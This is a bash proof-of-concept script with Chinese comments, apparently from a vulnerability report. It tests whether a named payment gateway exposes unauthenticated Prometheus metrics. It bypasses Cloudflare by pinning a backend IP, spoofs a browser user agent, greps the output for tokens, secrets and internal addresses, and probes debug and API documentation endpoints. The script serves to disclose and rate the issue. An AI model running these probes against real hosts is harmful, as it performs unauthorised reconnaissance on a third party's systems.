#!/usr/bin/env bash
# telebirr 支付网关 /metrics 未鉴权 Prometheus 指标 —— 复现脚本
# 用法: ./telebirr_metrics_poc.sh [HOST] [IP]
#   例: ./telebirr_metrics_poc.sh telebirr.betika.co.tz 34.76.101.51
# 说明: 该实例绕开 Cloudflare，必须 --resolve 直连后端 IP 并 --noproxy '*'
set -u
H="${1:-telebirr.betika.co.tz}"
IP="${2:-34.76.101.51}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
OUT=telebirr_metrics.txt
R="--resolve ${H}:443:${IP}"

# ① 一发定性：/metrics 是否匿名可读
echo "=== [1] GET /metrics ==="
curl -sk --noproxy '*' -A "$UA" $R -D headers.txt "https://${H}/metrics" -o "$OUT"
head -6 headers.txt
echo "--- size ---"; wc -l "$OUT"; wc -c "$OUT"

# ② Go 运行时/进程关键指标
echo "=== [2] key metrics ==="
grep -E '^# HELP' "$OUT" | awk '{print $3}' | sort -u
grep -E '^go_info|^process_start_time_seconds|^process_max_fds|^process_open_fds|^promhttp_metric_handler_requests_total' "$OUT"

# ③ 敏感性快筛：业务字段 / 内网段 / 凭据关键词（命中才升级定级）
echo "=== [3] sensitivity grep ==="
grep -aicE 'msisdn|phone|transaction|account|balance|token|secret|url|10\.[0-9]+\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.' "$OUT" \
  && echo "[!] 命中关键词，逐条人工确认" || echo "[+] 仅默认 go_/process_/promhttp_ 指标，无业务字段"

# ④ 阳性/阴性对照：确认该 vhost 是真实应用，而非共享默认后端
echo "=== [4] vhost controls (same IP) ==="
curl -sk --noproxy '*' -A "$UA" $R "https://${H}/" -o root_body.txt -w "/         %{http_code} %{size_download}B\n"
head -c 120 root_body.txt; echo
curl -sk --noproxy '*' -A "$UA" --resolve "gw.${H#*.}:443:${IP}" "https://gw.${H#*.}/metrics" -o /dev/null -w "gw host /metrics %{http_code} %{size_download}B\n"

# ⑤ 边界：pprof / expvar / 健康与文档端点是否也暴露
echo "=== [5] boundary ==="
for p in debug/pprof/ debug/vars healthz version buildinfo api swagger openapi.json; do
  curl -sk --noproxy '*' -A "$UA" $R -o /dev/null -w "/$p %{http_code} %{size_download}B\n" "https://${H}/$p"
done

# 判据: HTTP/2 200 + content-type: text/plain; version=0.0.4 + 正文含 go_info{version="go1.21.5"} 1
# 定级: 指标名仅 go_*/process_*/promhttp_* 且业务关键词 0 命中 -> low（运行时指纹 + 容量情报）